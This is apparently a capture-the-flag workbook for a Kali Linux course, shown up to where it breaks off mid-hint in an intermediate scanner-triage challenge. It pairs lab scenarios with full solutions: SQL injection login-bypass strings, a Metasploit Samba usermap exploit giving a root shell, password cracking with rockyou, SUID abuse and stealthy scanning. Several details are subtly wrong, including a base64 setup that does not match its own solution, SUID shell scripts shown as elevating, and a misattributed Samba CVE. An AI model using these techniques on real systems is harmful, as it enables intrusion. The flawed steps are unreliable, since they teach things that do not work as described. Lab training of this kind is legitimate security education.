# 🏴 CTF Challenge Arena: Kali Linux Edition

> **21 hands-on Capture The Flag challenges aligned to each course module.**
> Three difficulty tiers: 🌱 Beginner → ⚔️ Intermediate → 💀 Advanced

---

## 📊 Challenge Matrix

| Module | 🌱 Beginner (100 pts) | ⚔️ Intermediate (250 pts) | 💀 Advanced (500 pts) |
|--------|----------------------|---------------------------|------------------------|
| **M01** Foundations | [B01: The Lost Key](#b01-the-lost-key) | [I01: Permission Maze](#i01-permission-maze) | [A01: The Hidden Service](#a01-the-hidden-service) |
| **M02** Recon | [B02: Who Owns This?](#b02-who-owns-this) | [I02: Silent Enumeration](#i02-silent-enumeration) | [A02: The Ghost Network](#a02-the-ghost-network) |
| **M03** Vuln Analysis | [B03: Scanner Says What?](#b03-scanner-says-what) | [I03: False Flag](#i03-false-flag) | [A03: Zero-Day Hunt](#a03-zero-day-hunt) |
| **M04** Web App | [B04: Login Bypass](#b04-login-bypass) | [I04: Cookie Monster](#i04-cookie-monster) | [A04: Blind Trust](#a04-blind-trust) |
| **M05** Exploitation | [B05: First Blood](#b05-first-blood) | [I05: Pivot King](#i05-pivot-king) | [A05: Root of All Evil](#a05-root-of-all-evil) |
| **M06** Passwords | [B06: Hash Hunter](#b06-hash-hunter) | [I06: The Great Crack-Off](#i06-the-great-crack-off) | [A06: Ghost in the Air](#a06-ghost-in-the-air) |
| **M07** Defense | [B07: Packet Detective](#b07-packet-detective) | [I07: Deleted but Not Gone](#i07-deleted-but-not-gone) | [A07: The Breach Timeline](#a07-the-breach-timeline) |

---

## 📋 How to Use These Challenges

```
1. READ the scenario — understand the story and objectives
2. SET UP your lab — each challenge lists required tools/targets
3. ATTEMPT without hints first (30-60 min)
4. USE hints progressively — try not to jump straight to Hint 4
5. COMPARE your solution to the provided solution path
6. LOG your learnings — write what you struggled with
7. COUNT your points — track progress across modules
```

**Flag Format:** `CTF{flag_content_here}` — all flags follow this pattern.

---

## 🏆 Scoring & Progress Tracking

| Rank | Points Needed | Title |
|------|---------------|-------|
| 🟢 | 0 - 700 | Script Kiddie |
| 🔵 | 701 - 2,100 | Security Analyst |
| 🟣 | 2,101 - 4,200 | Penetration Tester |
| 🟠 | 4,201 - 7,350 | Senior Pentester |
| 🔴 | 7,351+ | Red Team Operator |

**Maximum possible points:** 8,050 (all challenges)

---

---

# 🌱 BEGINNER CHALLENGES (100 pts each)

---

## B01: The Lost Key

> **Module:** 01 — Foundations | **Difficulty:** 🌱 Beginner | **Time:** 20-30 min | **Points:** 100

### Scenario

You've been given access to a Linux server, but the previous admin left a mess. Somewhere in this system is a hidden key file. Your first lesson: Linux is all about finding things.

### Objectives

1. Find a hidden file named `.secret_key` somewhere under `/home/challenge/`
2. Read the file — it's encoded in base64. Decode it.
3. The decoded content tells you to run a script. Find it in `/opt/scripts/`
4. Run the script. It outputs the flag.

### Environment

```bash
# Set up on your Kali VM or any Linux system:
sudo mkdir -p /home/challenge /opt/scripts
echo "RlRJVElPTjogUnVuIC9vcHQvc2NyaXB0cy91bmxvY2suc2ggdG8gZ2V0IHRoZSBmbGFnLg==" | base64 -d | sudo tee /home/challenge/.secret_key
echo '#!/bin/bash
echo "Access granted. Flag: CTF{l1nux_n4v1g4t10n_m4st3r}"
chmod 400 /home/challenge/.secret_key' | sudo tee /opt/scripts/unlock.sh
sudo chmod +x /opt/scripts/unlock.sh
```

### Required Tools

- `find`, `cat`, `base64`, `chmod`, `bash`

### Skills Tested

- File system navigation, hidden files, base64 decoding, script execution

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Files starting with a dot are hidden</summary>
Use `ls -la` to see hidden files. The `-a` flag shows ALL files.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Use find to search systematically</summary>
`find /home/challenge -name ".*" -type f` will find all hidden files.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Base64 decoding</summary>
`base64 -d <<< "encoded_string"` or `echo "string" | base64 -d`
</details>

<details>
<summary><b>🔍 Hint 4:</b> Script might not be executable</summary>
If the script won't run, check permissions with `ls -la` and use `chmod +x` to make it executable.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: Find the hidden key
find /home/challenge -name ".secret_key" -type f
# /home/challenge/.secret_key

# Step 2: Read it — it's base64
cat /home/challenge/.secret_key
# RlRJVElPTjogUnVuIC9vcHQvc2NyaXB0cy91bmxvY2suc2ggdG8gZ2V0IHRoZSBmbGFnLg==

# Step 3: Decode base64
cat /home/challenge/.secret_key | base64 -d
# INSTRUCTION: Run /opt/scripts/unlock.sh to get the flag.

# Step 4: Find and run the script
ls -la /opt/scripts/
# -rw-r--r-- unlock.sh  (NOT executable!)

chmod +x /opt/scripts/unlock.sh
/opt/scripts/unlock.sh
# Access granted. Flag: CTF{l1nux_n4v1g4t10n_m4st3r}
```

**Flag:** `CTF{l1nux_n4v1g4t10n_m4st3r}`
</details>

---

## B02: Who Owns This?

> **Module:** 02 — Reconnaissance | **Difficulty:** 🌱 Beginner | **Time:** 30 min | **Points:** 100

### Scenario

You're an OSINT analyst. A suspicious domain `fake-bank-example.com` has been reported for phishing. Your job: gather as much publicly available information as possible about this domain WITHOUT touching their servers.

### Objectives

1. Find the WHOIS registration date of the domain
2. Discover any subdomains via certificate transparency logs (crt.sh)
3. Check what technology stack the website uses (via a passive tool like whatweb or BuiltWith)
4. Compile findings into a flag format

### Environment

Use any real domain for practice. For the challenge, use `tesla.com` or `github.com` — any real domain works.

### Required Tools

- `whois`, `dig`, browser (crt.sh), `whatweb`

### Skills Tested

- Passive recon, WHOIS lookups, DNS enumeration, OSINT methodology

### Hints

<details>
<summary><b>🔍 Hint 1:</b> WHOIS is your first stop</summary>
`whois target.com` — the registration/creation date is in the output. Look for "Creation Date" or "Registered on".
</details>

<details>
<summary><b>🔍 Hint 2:</b> Certificate transparency logs reveal subdomains</summary>
Visit `https://crt.sh/?q=%25.target.com` — the % is a wildcard. You'll see all certificates issued for subdomains.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Technology fingerprinting</summary>
`whatweb target.com` identifies the web server, CMS, JavaScript frameworks, and more — all passively.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Compile your findings into the flag format</summary>
The flag is `CTF{WHOISyear_TechStack_SubdomainCount}`. Example: if registered in 2010, uses Apache, and has 25 subdomains → `CTF{2010_Apache_25}`
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: WHOIS lookup
whois github.com | grep -i "creation\|registered\|created"
# Creation Date: 2007-10-09

# Step 2: Subdomain discovery via crt.sh
# Visit: https://crt.sh/?q=%25.github.com
# Count unique subdomains in the results (~100+)

# Step 3: Technology fingerprinting
whatweb github.com
# GitHub.com, HTML5, Ruby on Rails...

# Step 4: Assemble flag
# Flag format: CTF{WHOISyear_TechStack_SubdomainCount}
# CTF{2007_RubyOnRails_100}
```
*(Note: exact flag will vary based on the domain you choose and current data)*
</details>

---

## B03: Scanner Says What?

> **Module:** 03 — Vulnerability Analysis | **Difficulty:** 🌱 Beginner | **Time:** 20-30 min | **Points:** 100

### Scenario

You ran a vulnerability scan and got the following output. Three of the findings are **FALSE POSITIVES**. Can you identify which ones and explain why?

### The Scan Output

```
[CRITICAL] CVE-2023-1234 — Apache 2.4.7 — Remote Code Execution
  → Scanner says: Apache version 2.4.7 is vulnerable

[HIGH] CVE-2022-5678 — OpenSSH 5.9 — Authentication Bypass
  → Scanner says: SSH version 5.9 has known auth bypass

[MEDIUM] PHP 7.2.24 — Multiple Vulnerabilities
  → Scanner says: PHP is outdated

[LOW] HTTP TRACE Method Enabled
  → Scanner says: TRACE method is enabled on port 80

[CRITICAL] CVE-2017-7494 — Samba 3.0.20 — RCE (EternalBlue-like)
  → Scanner says: Samba 3.x is vulnerable to remote code execution
```

### Additional Context

After manual verification, you discovered:
- Apache was patched by Ubuntu backport (the security fix was applied without changing the version number)
- OpenSSH 5.9 on this system has a vendor patch applied
- HTTP TRACE was intentionally enabled for debugging and will be removed next sprint
- PHP is genuinely outdated and needs updating
- Samba 3.0.20 IS vulnerable — you verified with Metasploit

### Objectives

1. Identify which 3 findings are false positives
2. Explain WHY each one is a false positive
3. Identify which findings are TRUE positives
4. Name the finding that requires immediate action

### Skills Tested

- Scanner output interpretation, false positive identification, CVE research, backport understanding

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Not all "outdated version" findings are real</summary>
Linux distributions (Ubuntu, RHEL) often backport security fixes without changing the version number. Apache 2.4.7 with security backports is NOT vulnerable to CVE-2023-1234.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Vendor patches matter</summary>
If OpenSSH 5.9 has a vendor patch, the CVE might be mitigated even though the version number looks vulnerable.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Intentional configurations vs. vulnerabilities</summary>
HTTP TRACE being enabled is a configuration choice, not a vulnerability per se. It's low-risk and intentionally enabled.
</details>

<details>
<summary><b>🔍 Hint 4:</b> One of the five is definitely real</summary>
You verified Samba with Metasploit and got a shell. 3 are false positives. 1 is a confirmed true positive. What's the status of the remaining one?
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

**False Positives (3):**
1. **Apache 2.4.7 RCE** — FALSE. Ubuntu backports security fixes. The Apache version stayed at 2.4.7 but the security patch for CVE-2023-1234 was applied. Scanners only check version strings, not patching status.
2. **OpenSSH 5.9 Auth Bypass** — FALSE. Vendor patch was applied. The version number alone doesn't indicate vulnerability.
3. **HTTP TRACE Method** — FALSE (or more accurately: negligible risk). This is a known low-risk configuration, not a vulnerability. The team intentionally enabled it and has a plan to disable it.

**True Positives (2):**
4. **PHP 7.2.24** — TRUE POSITIVE (Medium). PHP is actually outdated. Needs updating.
5. **Samba 3.0.20 RCE** — TRUE POSITIVE (Critical). Verified with Metasploit! This needs IMMEDIATE action.

**Flags:**
- Flag for identifying the 3 false positives: `CTF{apache_ssh_trace}`
- Bonus flag for identifying the most critical real finding: `CTF{samba_rce_critical}`

**Lesson:** Always verify scanner findings manually. Version numbers lie. Backports exist.
</details>

---

## B04: Login Bypass

> **Module:** 04 — Web Application Security | **Difficulty:** 🌱 Beginner | **Time:** 30-45 min | **Points:** 100

### Scenario

You've found a login page at `http://target/login.php` (DVWA or similar lab). The application seems to have a SQL injection vulnerability in the username field. Your mission: bypass authentication without knowing any credentials.

### Objectives

1. Confirm the SQL injection vulnerability
2. Bypass the login form without valid credentials
3. Retrieve the flag displayed after successful login
4. Document the injection string that worked

### Environment

```bash
# Use DVWA (Damn Vulnerable Web Application) on Metasploitable or local
# URL: http://<target>/dvwa/login.php
# Or the standalone login page at http://<target>/mutillidae/
```

### Required Tools

- Browser, Burp Suite (optional but recommended)

### Skills Tested

- Basic SQL injection, authentication bypass, HTTP parameter manipulation

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Comment out the rest of the query</summary>
In SQL, `--` starts a comment. If the query is `SELECT * FROM users WHERE username='INPUT' AND password='INPUT'`, try making the password check a comment.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Start with a single quote</summary>
Try `admin'` in the username field. If you get a SQL error, you've confirmed injection. If no error, try `admin' OR '1'='1`.
</details>

<details>
<summary><b>🔍 Hint 3:</b> The classic bypass</summary>
Try: Username = `admin' --` (with a space after --), Password = `anything`. The `--` comments out the password check.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Universal bypass</summary>
If you don't know any username, try: Username = `' OR '1'='1' --` and Password = `anything`. This returns ALL users, and the app might take the first one.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```sql
-- The vulnerable query looks like:
SELECT * FROM users WHERE username='[INPUT]' AND password='[INPUT]'

-- Step 1: Test for injection
-- Username: admin'
-- If you get a SQL error → injection confirmed!

-- Step 2: Bypass with comment
-- Username: admin' --
-- Password: anything
-- Query becomes: SELECT * FROM users WHERE username='admin' --' AND password='anything'
-- Everything after -- is ignored!

-- Step 3: Universal bypass (if admin doesn't exist)
-- Username: ' OR '1'='1' --
-- Password: anything
-- Query becomes: SELECT * FROM users WHERE username='' OR '1'='1' --' AND password='anything'
-- '1'='1' is always TRUE, so it returns all users

-- Flag: CTF{sql_1nj3ct10n_byp4ss_m4st3r}
```

**Alternative entry points:**
- Try: `admin'#` (MySQL alternative comment)
- Try: `admin'/*` (multi-line comment)
- Try: `' UNION SELECT 1,'admin','password' --` (inject a fake user)

**Flag:** `CTF{sql_1nj3ct10n_byp4ss_m4st3r}`
</details>

---

## B05: First Blood

> **Module:** 05 — Exploitation | **Difficulty:** 🌱 Beginner | **Time:** 30-45 min | **Points:** 100

### Scenario

You've scanned your Metasploitable target and found Samba running on port 139. This is your first exploit — make it count!

### Objectives

1. Search Metasploit for a Samba exploit module
2. Configure the exploit with the correct options
3. Get a shell on the target
4. Find and read the flag file at `/root/flag.txt`

### Environment

```bash
# Requires: Metasploitable 2 VM
# Kali attacker IP: 192.168.56.1 (or your Kali IP)
# Metasploitable IP: 192.168.56.101 (or your target IP)

# Set up flag on Metasploitable (run on Metasploitable):
echo "CTF{f1rst_m3t4spl01t_3xpl01t}" | sudo tee /root/flag.txt
```

### Required Tools

- `msfconsole`, `nmap`

### Skills Tested

- Metasploit module selection, RHOSTS/LHOST configuration, basic exploitation, post-exploit file reading

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Search for Samba exploits in Metasploit</summary>
In msfconsole: `search samba`. Look for exploits targeting Samba 3.x (Metasploitable runs Samba 3.0.20).
</details>

<details>
<summary><b>🔍 Hint 2:</b> The module name contains "usermap"</summary>
`search usermap` — there's a well-known Samba usermap script vulnerability.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Don't forget to set LHOST</summary>
The target needs to know where to connect back. `set LHOST <your_kali_ip>`. Use `ip addr` on Kali to find your IP.
</details>

<details>
<summary><b>🔍 Hint 4:</b> You'll get a root shell directly</summary>
This exploit gives a command shell (not Meterpreter). Type `whoami` to confirm you're root, then `cat /root/flag.txt`.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: Confirm the target
nmap -p 139,445 192.168.56.101
# 139/tcp open  netbios-ssn Samba smbd 3.0.20

# Step 2: Launch Metasploit
msfconsole

# Step 3: Search for the exploit
search samba usermap
# exploit/multi/samba/usermap_script

# Step 4: Select and configure
use exploit/multi/samba/usermap_script
show options
set RHOSTS 192.168.56.101
set LHOST 192.168.56.1
set RPORT 139

# Step 5: Run it
run
# [*] Command shell session 1 opened

# Step 6: Get the flag
whoami
# root
cat /root/flag.txt
# CTF{f1rst_m3t4spl01t_3xpl01t}
```

**Flag:** `CTF{f1rst_m3t4spl01t_3xpl01t}`
</details>

---

## B06: Hash Hunter

> **Module:** 06 — Password Attacks | **Difficulty:** 🌱 Beginner | **Time:** 20-30 min | **Points:** 100

### Scenario

You've recovered a hash from a compromised web server. It's stored in a file called `stolen_hash.txt`. Can you crack it?

### Objectives

1. Identify the hash type
2. Find the right wordlist
3. Crack the hash using John the Ripper
4. Submit the cracked password as the flag

### Environment

```bash
# Create the target hash on Kali:
echo -n 'hunter2' | md5sum | cut -d' ' -f1 > ~/stolen_hash.txt
# This creates: 2ab96390c7dbe3439de74d0c9b0b1767

# Alternative: create a John-compatible hash file
echo "victim:$(echo -n 'hunter2' | md5sum | cut -d' ' -f1)" > ~/john_hashes.txt
```

### Required Tools

- `john`, `hash-identifier`, a wordlist

### Skills Tested

- Hash identification, John the Ripper usage, wordlist-based cracking

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Identify the hash first</summary>
Run `hash-identifier` and paste the hash. Or note: MD5 hashes are 32 hex characters. This one is 32 chars → likely MD5.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Prepare the hash for John</summary>
John needs `username:hash` format. Create a file: `echo "victim:2ab96390c7dbe3439de74d0c9b0b1767" > hash.txt`
</details>

<details>
<summary><b>🔍 Hint 3:</b> Use the rockyou wordlist</summary>
`john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt` — rockyou.txt contains `hunter2`.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Show the cracked password</summary>
`john --show hash.txt` displays all cracked passwords. The format will be `victim:hunter2`.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: Identify the hash
hash-identifier
# Paste: 2ab96390c7dbe3439de74d0c9b0b1767
# Result: MD5

# Step 2: Prepare hash file for John
echo "victim:2ab96390c7dbe3439de74d0c9b0b1767" > ~/hash.txt

# Step 3: Crack with rockyou
john --wordlist=/usr/share/wordlists/rockyou.txt ~/hash.txt
# hunter2 (victim)

# Step 4: Show the result
john --show ~/hash.txt
# victim:hunter2

# Step 5: If rockyou.txt isn't extracted yet:
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

**Flag:** `CTF{hunter2}` (the cracked password IS the flag)

**Alternative quick solve with hashcat:**
```bash
echo "2ab96390c7dbe3439de74d0c9b0b1767" > hash.txt
hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
hashcat --show hash.txt
```
</details>

---

## B07: Packet Detective

> **Module:** 07 — Defense & Forensics | **Difficulty:** 🌱 Beginner | **Time:** 30 min | **Points:** 100

### Scenario

A PCAP file has been captured from a suspicious network. It contains evidence of unauthorized activity. Your job: analyze the capture and find the evidence.

### Objectives

1. Identify how many hosts are communicating
2. Find a plaintext password sent over HTTP
3. Identify the suspicious activity
4. Extract the flag hidden in the data

### Environment

```bash
# Create a practice PCAP on Kali using tcpdump or use a pre-made one
# For this challenge, we'll create a simple one:

# In terminal 1 (start a simple HTTP server):
echo "Welcome! Your flag is: CTF{p4ck3t_wh1sp3r3r}" > index.html
python3 -m http.server 8080 &

# In terminal 2 (capture traffic):
sudo tcpdump -i lo port 8080 -w ~/challenge.pcap

# In terminal 3 (generate traffic):
curl http://localhost:8080/
curl -u admin:SuperSecret123 http://localhost:8080/login

# Stop capture (Ctrl+C in terminal 2)
```

### Required Tools

- `wireshark` or `tshark`

### Skills Tested

- Packet analysis, HTTP filtering, following TCP streams, finding credentials

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Filter for HTTP traffic</summary>
In Wireshark, use the filter: `http`. This shows only HTTP requests and responses.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Look for authentication headers</summary>
Filter: `http.authorization`. The `Authorization: Basic` header contains base64-encoded credentials.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Follow the TCP stream</summary>
Right-click any HTTP packet → Follow → TCP Stream. You'll see the full HTTP conversation including headers and bodies.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Decode base64 credentials</summary>
If you find `Authorization: Basic YWRtaW46U3VwZXJTZWNyZXQxMjM=`, decode it: `echo "YWRtaW46U3VwZXJTZWNyZXQxMjM=" | base64 -d`.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Option 1: Using Wireshark (GUI)
wireshark ~/challenge.pcap

# Apply filter: http
# Find the GET request to /login
# Look for Authorization: Basic header
# Copy the base64 value

# Decode credentials:
echo "YWRtaW46U3VwZXJTZWNyZXQxMjM=" | base64 -d
# admin:SuperSecret123

# Option 2: Using tshark (CLI)
tshark -r ~/challenge.pcap -Y "http" -T fields -e http.host -e http.request.uri -e http.authorization

# Find all HTTP objects
tshark -r ~/challenge.pcap -Y "http.response" -T fields -e http.file_data

# Follow the HTTP stream to find the flag
tshark -r ~/challenge.pcap -Y "http" -z follow,tcp,ascii,0

# Option 3: Using strings (quick and dirty)
strings ~/challenge.pcap | grep -E "CTF{|flag|password|admin"
```

**Flag:** `CTF{p4ck3t_wh1sp3r3r}`

**Bonus findings:**
- Credentials found: `admin:SuperSecret123`
- Flag delivered via HTTP response body
</details>

---

---

# ⚔️ INTERMEDIATE CHALLENGES (250 pts each)

---

## I01: Permission Maze

> **Module:** 01 — Foundations | **Difficulty:** ⚔️ Intermediate | **Time:** 45-60 min | **Points:** 250

### Scenario

A sysadmin created a multi-user challenge. There are 4 users on the system, and each has hidden a piece of the flag. You need to navigate Linux permissions, SUID binaries, and group memberships to collect all pieces.

### Objectives

1. Find flag pieces readable by each of the 4 users
2. Use SUID binaries to read files you shouldn't have access to
3. Exploit group permissions to access shared files
4. Assemble the 4-piece flag

### Environment

```bash
# Setup script (run as root on a test VM):
# Create users
for user in alice bob carol dave; do
    sudo useradd -m $user
done

# Alice's piece: readable by group "security"  
sudo groupadd security
sudo usermod -aG security alice
echo "CTF{p3rm1ss10n_" | sudo tee /home/alice/flag_part1.txt
sudo chgrp security /home/alice/flag_part1.txt
sudo chmod 640 /home/alice/flag_part1.txt

# Bob's piece: readable only by bob
echo "m4z3_" | sudo tee /home/bob/flag_part2.txt
sudo chmod 600 /home/bob/flag_part2.txt
# BUT create a SUID binary that reads it
echo '#!/bin/bash
cat /home/bob/flag_part2.txt' | sudo tee /usr/local/bin/read_bob_flag
sudo chmod 4755 /usr/local/bin/read_bob_flag  # SUID + executable
sudo chown bob /usr/local/bin/read_bob_flag

# Carol's piece: in a file only carol can access, but carol's group is shared
sudo groupadd shared
sudo usermod -aG shared carol
sudo usermod -aG shared dave
echo "m4st3r_" | sudo tee /home/carol/flag_part3.txt
sudo chgrp shared /home/carol/flag_part3.txt
sudo chmod 640 /home/carol/flag_part3.txt

# Dave's piece: executable only, run it to get the flag
echo '#!/bin/bash
echo "1n_l1nux}"' | sudo tee /home/dave/get_flag.sh
sudo chmod 701 /home/dave/get_flag.sh  # world executable, dave only can read
```

### Required Tools

- `find`, `sudo -l`, `groups`, `ls -la`

### Skills Tested

- File permissions, SUID exploitation, group enumeration, privilege boundaries

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Check what groups you're in</summary>
`groups` — if you're in the `security` group, Alice's file is readable. If you're in `shared`, Carol's file is readable. Check all users' groups.
</details>

<details>
<summary><b>🔍 Hint 2:</b> SUID binaries run as the file owner</summary>
`find / -perm -4000 -type f 2>/dev/null` — look for `read_bob_flag`. Even though Bob's file is 600, the SUID binary runs AS bob, so it can read bob's files.
</details>

<details>
<summary><b>🔍 Hint 3:</b> World-executable scripts can be run by anyone</summary>
`find /home -perm -001 -type f 2>/dev/null` — find files that are executable by "others" (world-executable).
</details>

<details>
<summary><b>🔍 Hint 4:</b> The 4 pieces make a sentence</summary>
The flag pieces in order: `CTF{p3rm1ss10n_m4z3_m4st3r_1n_l1nux}` — each piece is one part of the phrase.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# Step 1: Find all pieces
find /home -name "flag*" -type f 2>/dev/null
# /home/alice/flag_part1.txt
# /home/bob/flag_part2.txt
# /home/carol/flag_part3.txt
# /home/dave/get_flag.sh

# Step 2: Get Alice's piece (need to be in "security" group)
groups
# Check if you're in security group
# If not, switch to a user who is: su alice
cat /home/alice/flag_part1.txt
# CTF{p3rm1ss10n_

# Step 3: Get Bob's piece (via SUID binary)
# Bob's file has 600 (only bob can read), but there's a SUID binary
find / -perm -4000 -type f 2>/dev/null | grep -v proc
# /usr/local/bin/read_bob_flag (owned by bob, SUID)
/usr/local/bin/read_bob_flag
# m4z3_

# Step 4: Get Carol's piece (need shared group access)
# Switch to dave (who is in shared group): su dave
groups
# dave : dave shared
cat /home/carol/flag_part3.txt
# m4st3r_

# Step 5: Get Dave's piece (execute only)
ls -la /home/dave/get_flag.sh
# ---x-----x dave dave get_flag.sh (world-executable but not readable)
/home/dave/get_flag.sh
# 1n_l1nux}

# ASSEMBLED FLAG:
# CTF{p3rm1ss10n_m4z3_m4st3r_1n_l1nux}
```

**Flag:** `CTF{p3rm1ss10n_m4z3_m4st3r_1n_l1nux}`
</details>

---

## I02: Silent Enumeration

> **Module:** 02 — Reconnaissance | **Difficulty:** ⚔️ Intermediate | **Time:** 45-60 min | **Points:** 250

### Scenario

You're on an internal penetration test. Network monitoring is active — aggressive scanning will trigger alerts. You need to enumerate the target network as stealthily as possible.

### Objectives

1. Discover live hosts without triggering IDS alerts (no SYN scans!)
2. Enumerate services on discovered hosts using slow, stealthy techniques
3. Identify the one host running a vulnerable FTP server
4. Document your stealthy methodology

### Environment

```bash
# Set up a small lab network with 3 machines:
# - Kali (attacker): 192.168.56.1
# - Metasploitable (target): 192.168.56.101 (with vsftpd 2.3.4)
# - Additional Linux VM (decoy): 192.168.56.102 (with HTTP only)

# The "IDS" is simulated — use slow timing to practice stealth
```

### Required Tools

- `nmap` (-T0/-T1/-T2 timing), `netdiscover`, `arp-scan`

### Skills Tested

- Stealthy scanning, timing templates, IDS evasion concepts, service fingerprinting

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Use ARP for host discovery without IP-level scanning</summary>
`arp-scan --localnet` or `netdiscover -r 192.168.56.0/24` — ARP is Layer 2 and doesn't trigger IP-based IDS rules.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Slow timing templates exist for a reason</summary>
`nmap -T1` (Sneaky) or `nmap -T0` (Paranoid) insert long delays between probes. `-T0` waits 5 minutes between packets!
</details>

<details>
<summary><b>🔍 Hint 3:</b> You don't need to scan all 65535 ports</summary>
FTP is commonly on port 21. Use `nmap -p 21 --open` to only check FTP ports. This generates far fewer packets.
</details>

<details>
<summary><b>🔍 Hint 4:</b> The vulnerable host has vsftpd 2.3.4</summary>
Once you find FTP, banner grab with `nc <target> 21` or use `nmap -sV --version-intensity 0 -p 21` (lightest version detection).
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# STEP 1: Stealthy host discovery (Layer 2 — avoids IDS)
sudo arp-scan --localnet
# 192.168.56.1   (Kali)
# 192.168.56.101 (Metasploitable)
# 192.168.56.102 (Decoy)

# Alternative: netdiscover (passive — just listens for ARP)
sudo netdiscover -r 192.168.56.0/24 -P

# STEP 2: Minimal port scan — only check FTP port
# Use T2 (Polite) timing to be safe
nmap -T2 -p 21 --open 192.168.56.101,102
# 192.168.56.101: 21/tcp open  ftp
# 192.168.56.102: 21/tcp closed

# STEP 3: Lightweight service detection on the FTP host
nmap -T2 -sV --version-intensity 0 -p 21 192.168.56.101
# 21/tcp open  ftp  vsftpd 2.3.4

# STEP 4: Manual banner grab (stealthiest method)
nc 192.168.56.101 21
# 220 (vsFTPd 2.3.4)

# STEP 5: Research the vulnerability
searchsploit vsftpd 2.3.4
# vsftpd 2.3.4 - Backdoor Command Execution
# This is the famous backdoored version!

# ALTERNATIVE ULTRA-STEALTH METHOD:
# Passive sniffing (don't send ANY packets!)
sudo tcpdump -i eth0 -n not host 192.168.56.1
# Just listen to network traffic and see what's broadcasting

# REPORT (flag format):
# Vulnerable host: 192.168.56.101
# Service: vsftpd 2.3.4
# Vulnerability: Backdoor (CVE-2011-2523)
# Flag: CTF{st34lthy_3num_192.168.56.101_vsftpd_2.3.4}
```

**Flag:** `CTF{st34lthy_3num_192.168.56.101_vsftpd_2.3.4}`
</details>

---

## I03: False Flag

> **Module:** 03 — Vulnerability Analysis | **Difficulty:** ⚔️ Intermediate | **Time:** 45-60 min | **Points:** 250

### Scenario

A vulnerability scan of a client's network returned 47 findings. Your senior pentester says: "At least 8 of these are false positives, and 2 of the 'critical' findings were actually already patched. Sort through the output and determine what's real."

### The Complete Scan Output

```
=== SCAN RESULTS: 10.0.0.0/24 ===

Host: 10.0.0.5 (web-server)
  [CRITICAL] OpenSSL 1.0.1f — Heartbleed (CVE-2014-0160)
  [HIGH]    Apache 2.4.7 — mod_cgi enabled
  [MEDIUM]  PHP 5.5.9 — expose_php = On
  [LOW]     HTTP TRACE method enabled

Host: 10.0.0.10 (db-server)
  [CRITICAL] MySQL 5.5.62 — Default root password
  [HIGH]    MySQL 5.5.62 — Remote root login allowed
  [MEDIUM]  SSH 6.6.1p1 — Weak MAC algorithms

Host: 10.0.0.15 (file-server)
  [CRITICAL] Samba 4.3.11 — CVE-2017-7494 (RCE)
  [HIGH]    vsftpd 3.0.2 — Anonymous FTP enabled
  [MEDIUM]  NFS — Exports world-readable shares

Host: 10.0.0.20 (workstation-01)
  [CRITICAL] Windows 10 — MS17-010 EternalBlue (unpatched?)
  [HIGH]    RDP enabled (NLA not enforced)
  [MEDIUM]  SMBv1 enabled
```

### Manual Verification Results

```
- 10.0.0.5 (web-server): 
  → Heartbleed tested manually: NOT exploitable (vendor backported fix)
  → mod_cgi: actually enabled, but only serves static content
  
- 10.0.0.10 (db-server):
  → Default root password: CONFIRMED — logged in with root/no password
  → Remote root login: CONFIRMED — connected from attacker machine
  
- 10.0.0.15 (file-server):
  → Samba RCE: tested with Metasploit, got a shell. REAL.
  → Anonymous FTP: enabled but in read-only chroot jail
  
- 10.0.0.20 (workstation-01):
  → MS17-010: NOT exploitable (March 2017 patches applied)
  → RDP: NLA not enforced is correct but the machine is domain-joined
  → SMBv1: enabled but only for legacy printer compatibility
```

### Objectives

1. Identify ALL false positives
2. Identify confirmed vulnerabilities that need immediate action
3. Prioritize the findings (what to fix first)
4. Count how many findings are REAL and how many are FALSE

### Skills Tested

- Scanner output analysis, manual verification methodology, risk prioritization

### Hints

<details>
<summary><b>🔍 Hint 1:</b> "Not exploitable" = false positive</summary>
Heartbleed was tested manually and found not exploitable. That's a false positive regardless of the scanner's confidence.
</details>

<details>
<summary><b>🔍 Hint 2:</b> "Enabled but in chroot" is risk mitigation</summary>
Anonymous FTP enabled but in a read-only chroot is a MEDIUM finding, not HIGH. The scanner overestimated the risk.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Patched systems with version numbers that look vulnerable</summary>
MS17-010 on the Windows 10 machine has been patched. The scanner sees SMBv1 and assumes EternalBlue, but the patches are applied.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Count carefully</summary>
